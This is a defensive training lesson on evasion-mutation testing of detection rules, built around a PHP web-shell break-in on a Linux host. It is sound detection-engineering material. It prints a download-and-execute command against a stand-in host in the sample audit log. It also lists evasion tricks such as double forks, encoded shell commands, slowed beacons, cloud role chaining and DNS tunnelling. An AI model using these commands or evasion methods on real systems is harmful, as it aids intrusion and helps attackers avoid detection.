## Break Your Own Rule: Evasion Mutations

### Advance Organizer

**Goal.** Change your attack replay data the way an attacker would, predict which rules go silent, harden them, and write down what still gets past.

**Prerequisite refreshers**

- **Detections as software (ch05.it06):** a rule is version-controlled, must fire on attack replays and stay silent on benign replays, and runs in shadow mode before it alerts anyone.
- **Names lie (ch01.it04):** `comm` and `argv` are self-reported, an executable path can be chosen, and a file hash identifies only exact bytes.
- **Beaconing (ch03.it05):** automated callbacks show up as rhythm, measured by the median gap between connections and the jitter around it (median absolute deviation, MAD).

**When to use this.** Use it after a rule passes its original tests and before you trust it. A passing test shows only that the rule catches the attack you already saw.

**Three new terms**

| Term | Meaning | Concrete case |
| --- | --- | --- |
| **Evasion mutation** | An edit to a *copy* of attack replay data that changes how the attacker acted while keeping what they achieved | Rename the implant file |
| **Brittle versus invariant field** | A brittle value can be changed cheaply without losing the goal. An invariant value or relationship is forced by a required step | File name (brittle); "this process was created by the web service" (invariant for a web break-in) |
| **Residual evasion statement** | A written list of mutations that still silence the rule, why they do, and what else covers them | "A payload that never writes a file is not caught" |

### The Starting Evidence

A PHP web application on host `web-07` is exploited. Here are two Linux audit records for the first shell. Records sharing serial `8811` describe one event. The long argument is hex-encoded.

```text
type=SYSCALL msg=audit(1796868845.870:8811): syscall=59 success=yes ppid=3188 pid=4410 auid=4294967295 euid=33 comm="sh" exe="/usr/bin/dash"
type=EXECVE  msg=audit(1796868845.870:8811): argc=3 a0="sh" a1="-c" a2=6375726C202D6F202F746D702F6B776F726B657264...
```

Decoded `a2`:

```text
curl -o /tmp/kworkerd http://203.0.113.50/u; chmod +x /tmp/kworkerd; /tmp/kworkerd &
```

Process and flow events after normalization (UTC, 2026-12-10):

| Time | Event | PID ← PPID | Detail |
| --- | --- | --- | --- |
| 02:14:05 | exec | 4410 ← 3188 (`php-fpm`) | `sh -c ...` |
| 02:14:06 | exec | 4411 ← 4410 | `curl` |
| 02:14:09 | exec | 4415 ← 4410 | `/tmp/kworkerd`, SHA-256 `9f2c…` |
| 02:14:10 | connect | 4415 | `203.0.113.50:443` |
| 02:15:10, 02:16:10, … | connect | 4415 | same destination, about every 60 s |

Four version-1 rules all fire on this replay:

```yaml
R-HASH:   exec where file_sha256 == "9f2c…"
R-CMD:    exec where parent_comm == "php-fpm" and comm == "sh"
                 and argv contains "203.0.113.50"
R-PARENT: exec where parent_comm == "php-fpm" and comm == "sh"
R-BEACON: group by (host, process_key, dst_ip), window 10m:
          count >= 5 and 55s <= median_gap <= 65s and jitter <= 2s
```

> [!question] Entry Prediction  
> Apply each mutation separately. Which rule or rules go silent?
>
> - **M-A:** append one byte to the implant and rename it `/tmp/.cache-x`.
> - **M-B:** the shell's argument becomes `echo <base64 text> | base64 -d | sh`.
> - **M-C:** `php-fpm` starts `perl`, and `perl` starts `sh`.
> - **M-D:** the implant calls out every 600 s instead of every 60 s.

> [!check]- Answer & Why
>
| Mutation | Goes silent | Why |
| --- | --- | --- |
| M-A | R-HASH | One added byte gives a different hash. |
| M-B | R-CMD | The outer shell's arguments no longer contain the address. |
| M-C | R-CMD, R-PARENT | The shell's immediate parent is now `perl`. |
| M-D | R-BEACON | The median gap is out of range, and a 10-minute window holds at most 2 connections. |
>
> M-B hides less than it seems to. When the decoded script runs `curl`, the kernel records `curl`'s real arguments, including the address. Encoding hid text from *one record*, not from the whole process tree.
>
> No single mutation silences all four rules, but an attacker can apply all four at once, and then every rule is silent.

### Conceptual Why + Worked Example

**Why this works.** A rule accepts certain record patterns and ignores everything else. Your original test checks one pattern. Mutations check the neighbouring patterns that an attacker can reach cheaply. Each silent mutant points to a predicate that depends on the attacker's choice. On the Pyramid of Pain, you want to depend on things that are expensive for the attacker to change.

**The procedure**

1. Confirm the rule fires on the original attack and stays silent on the benign replay.
2. For every field the rule reads, ask who chooses its value.
3. Mutate one thing at a time, and check that the attack would still work.
4. Predict fire or silent *before* running the replay.
5. Replace brittle predicates with required behaviour.
6. Rerun the original, every mutant, and the benign replay.
7. Write the residual evasion statement and commit the mutants as tests.

#### Step 1: Audit the fields

The starting results are confirmed above. Now classify what the host rules read.

| Field or relationship | Who controls it | Verdict |
| --- | --- | --- |
| File hash, `comm`, `argv`, file name | Attacker | Brittle |
| Immediate parent name | Attacker, by adding a step | Brittle |
| Destination address | Attacker, by using another server | Brittle |
| Web service appears among the process's **creators** | Forced by breaking in through that service | Invariant for this entry route |
| Program runs from a directory the web account can write | Forced if the web account drops a file and runs it; you control which directories are writable | Invariant for "drop and run" |
| That process or a descendant connects outward | Forced for direct remote control | Invariant for this procedure |

The last three come from required-step analysis (ch05.it03): get code running through the service, bring a tool, and talk to it.

#### Step 2: Mutate the parent relationship

A harder version of M-C is a **double fork**: a process creates a child, that child creates a grandchild, and the middle process exits. The orphaned grandchild is then adopted, here by PID 1.

```text
clone  t=02:14:08.10  creator=4410  child=4420
clone  t=02:14:08.11  creator=4420  child=4421
exit   t=02:14:08.12  pid=4420
execve t=02:14:09.00  pid=4421  ppid=1  exe=/tmp/.cache-x
```

```mermaid
flowchart TD
    W["php-fpm 3188"] -->|created| S["sh 4410"]
    S -->|created| M["middle process 4420, exits"]
    M -->|created| G["/tmp/.cache-x 4421"]
    I["PID 1"] -.->|"recorded parent at exec time"| G
```

The `ppid` field says who the parent is *now*. The `clone` records say who created the process. An ancestry walk over creation records, using the stable process key (PID plus start time), still reaches `php-fpm` (ch01.it06).

#### Step 3: Harden

```yaml
rule: web_lineage_runs_dropped_file_and_calls_out
version: 2
sequence:
  - id: dropped_exec
    event: exec
    select:
      creation_ancestor_exe: /usr/sbin/php-fpm8.3   # you choose what this service is
      exe_path_under: [/tmp, /var/tmp, /dev/shm, /var/www/app/uploads]
  - id: call_out
    event: connect
    select:
      actor: dropped_exec or its descendants        # by stable process key
    exclude:
      dst_ip_in: [10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 127.0.0.0/8]
window: 10m
```

The directory list must match what the web account can actually write to on that host. A missing directory is a free evasion.

#### Step 4: Rerun everything

| Replay | Result | Reason |
| --- | --- | --- |
| Original, M-A, M-B | Fires | No hash, name or argument is read |
| M-C, double fork | Fires | Creation ancestry still reaches `php-fpm` |
| M-D (slow beacon) | Fires | One outward connection is enough |
| Benign: app runs `/usr/bin/convert` | Silent | The web account cannot write `/usr/bin` |
| Benign: deploy job runs a script in `/tmp` | Silent | No `php-fpm` ancestor |
| Benign: app calls a payment service | Silent | No dropped program |
| **M-F:** `perl` one-liner connects out, no file | **Silent** | No program runs from a writable directory |
| **M-G:** implant sleeps 15 minutes before connecting | **Silent** | Outside the 10-minute window |

#### Step 5: State the residual evasion

| Still evades | Assumption it breaks | Cost to attacker | Other coverage |
| --- | --- | --- | --- |
| Installed interpreter only, no dropped file | Attacker brings a file | Limited to tools already present | Needs a separate reverse-shell rule |
| Code stays inside `php-fpm` | A new program runs | Must work within PHP | None at process level |
| Delayed first connection | Call-out follows within 10 min | Slower control | R-BEACON only if its rhythm matches |
| Data leaves as DNS queries through the internal resolver | An external `connect` occurs | Low bandwidth, more complex tool | DNS tunneling rule |
| Entry through another service | `php-fpm` is the way in | Needs a second weakness | A rule for that service |

**"Evasion-resistant" does not mean impossible to evade.** It means the cheap mutations you tested no longer work, and the remaining routes are written down where a reviewer can challenge them.

The same reasoning retires hash and address blocklists as a primary defence. They still help you search old logs for a known incident, but one byte or one new server defeats them.

### Faded Example: Harden the Beacon Rule

Raw flow record from the original attack:

```text
ts=02:15:10Z host=web-07 src=10.0.4.17:51514 dst=203.0.113.50:443 bytes_out=812 bytes_in=640 sni=cdn-sync.example
```

Three mutants of the timing:

- **S1:** fixed 600 s gap.
- **S2:** jittered gaps of 430, 520, 560, 610, 690, 740 and 770 s.
- **S3:** `cron` (the job scheduler) starts a fresh copy every 600 s, which connects once and exits.

A partial version-2 rule:

```yaml
group_by: ____(③)
window: 24h
select:
  count: ">= 12"
  jitter_over_median: "<= 0.2"
  hosts_contacting_destination: "<= 2"
```

> [!question] Fill the gaps
>
> 1. Which two version-1 conditions fail on S1?
> 2. For S2, compute jitter ÷ median gap. Does it pass?
> 3. What grouping key survives S3?
> 4. What is the longest fixed gap that can still produce 12 connections in 24 hours?
> 5. Write one residual evasion that uses a popular destination.

> [!check]- Answer & Why
>
> 1. The median gap (600 s) is outside 55–65 s, and a 10-minute window holds at most 2 connections, fewer than 5.
> 2. The median gap is 610 s. The absolute deviations, sorted, are 0, 50, 80, 90, 130, 160, 180, so the MAD is 90 s. $90 / 610 \approx 0.15$, which passes. A relative measure works at any speed.
> 3. `(host, destination)`. Each new copy has a new process key, so grouping by process leaves every group with one connection. Destination here means the server name when visible, otherwise the address.
> 4. Twelve connections need 11 gaps, so the longest is $24 / 11 \approx 2.18$ hours, about 2 h 11 min. Anything slower evades.
> 5. The attacker sends commands through a widely used service (trusted-service abuse). Many hosts contact it, so the rarity condition fails.
>
> Other valid residuals are rotating destinations, which splits the group, and very wide jitter. For gaps spread evenly within $\pm p$ of the centre, jitter ÷ median is about $p/2$, so spreads well beyond $\pm 40\%$ exceed 0.2.
>
> Rerun the benign replay: a single host polling its own vendor on a schedule would fire this rule. The 24-hour window also costs more stored state than the 10-minute one.

### Boundary Conditions & Failure Modes

| Failure | What goes wrong | Response |
| --- | --- | --- |
| Broken mutant | You rename `exe` but leave `comm` and `argv` inconsistent, or edit `ppid` without matching `clone` records | Change all dependent records together |
| Mutant loses the goal | A "silent" result describes an attack that would not work | Check that each step still has what it needs |
| All mutants pass | You tested only what you imagined | Have a second reviewer propose mutations |
| Over-generalizing | "Any child of the web service" also catches normal work | Rerun the benign replay after every change |
| Sensor gap or event loss | Replay passes, but live `clone` records are missing | Test collection on the host, separately from rule logic |
| Cross-source sequences | Clock skew reverses the apparent order | Allow for the ordering uncertainty window |

Collecting more logs does not repair a brittle predicate. A rule that reads a file name stays brittle however many records contain that name.

An alert from a hardened rule is also not an instruction to power off the host. Doing that first destroys running processes and memory that may show what the attacker did.

### Exit Check (Unassisted Problem & Transfer)

**Problem A: cloud trail.** Instance `i-0abc` runs `web-07` under role `app-web-role`. Its known addresses are `10.0.4.17` and `192.0.2.10`. These records are simplified:

```json
{"eventTime":"02:20:11Z","eventName":"GetCallerIdentity","role":"app-web-role","accessKeyId":"ASIA-K1","sourceIPAddress":"198.51.100.23"}
{"eventTime":"02:20:30Z","eventName":"ListRoles","role":"app-web-role","accessKeyId":"ASIA-K1","sourceIPAddress":"198.51.100.23"}
```

Version 1 is `sourceIPAddress == "198.51.100.23"`.

> [!question] Unassisted Problem  
> Consider two mutants. **X:** the attacker works from a new address. **Y:** from the instance itself, the attacker uses K1 to assume `ci-deploy-role`, receives key K2, and uses K2 from outside.  
> Predict version 1's behaviour, write a hardened rule, and give a residual evasion statement.

> [!check]- Answer & Why  
> **Prediction.** If Y's outside address is not the listed one, version 1 is silent on both. A rule saying "`app-web-role` used from an unknown address" catches X but misses Y: the `AssumeRole` call comes from the instance, and later calls show a different role.
>
> **Hardened rule.**
>
> 1. Start a tracked set with keys issued to the instance role.
> 2. When a tracked key calls `AssumeRole`, add the returned key from `responseElements.credentials.accessKeyId`.
> 3. Alert when any tracked key is used from outside the instance's known addresses, until it expires.
>
> **Why.** Issued-key linkage does for role chaining what creation records do for double forks. It follows who produced the identity, not its current name.
>
> **Benign tests.** Include legitimate role chaining, calls through private network endpoints, and calls a cloud service makes on the role's behalf, where the source field may hold a service name.
>
> **Residual evasion.** An attacker who sends every call through the compromised instance keeps an expected source address. A newly created long-term access key is not linked by step 2, so extend the linkage to key-creation responses or list it as uncovered. A missing or late `AssumeRole` record breaks or delays the chain.

**Problem B: transfer to DNS.** A tunneling rule groups by `(host, parent_domain)` over 5 minutes:

```yaml
unique_subdomains: ">= 100"
median_label_length: ">= 40"
query_type: "TXT"
```

> [!question] Novel Case  
> The attacker switches to `A` queries, uses 20-character labels, sends one query every 10 s, and spreads traffic over several parent domains. Which mutations silence the rule? Harden it and state what still evades.

> [!check]- Answer & Why  
> **Silencing.** The query type change and short labels each silence it. The slow rate gives only about 30 queries per 5 minutes, so that does too. Spreading over domains silences it once each group falls below 100.
>
> **One defensible hardening.** Remove query type and label length. Over 24 hours, alert if a `(host, parent_domain)` pair has at least 500 unique subdomains **or** at least 20,000 total subdomain characters. Moving data through names forces the attacker to send characters, whatever length each label has. These two numbers are starting values to test against benign replay.
>
> **Check.** One query every 10 s is 8,640 per day. Across 5 domains that is 1,728 names each, so the rule fires.
>
> **Residual evasion.** Across 18 domains, each gets 480 names and, at 20 characters each, 9,600 characters. Both stay under the limits, so the rule is silent. Sending less data or changing domains daily also evades. The attacker pays with more domains or slower transfer.
>
> **Benign risk.** Content delivery and security products can generate many unique names, so they belong in the benign replay.

### Retention Anchors

**Decision triggers**

- A rule reads a name, hash, address or exact timing: mutate that value.
- A rule reads an immediate parent: add a step, then double fork.
- A rule counts within a window: slow down, then split the group.
- A rule reads one identity: chain to another.

**Invariants of the method**

- A mutant must still achieve the attacker's goal.
- Predict before you run.
- Every hardening change reruns attack, mutant and benign replays.
- "Invariant" always means *for a stated goal, procedure and sensor*.

**Error traps**

- "Encoded means invisible." Check what later `execve` records reveal.
- "`ppid` is ancestry." Use creation records.
- "All tests pass, so it cannot be evaded." Write the residual statement.
- "A longer window fixes slowness." It only moves the limit, so calculate the new one.
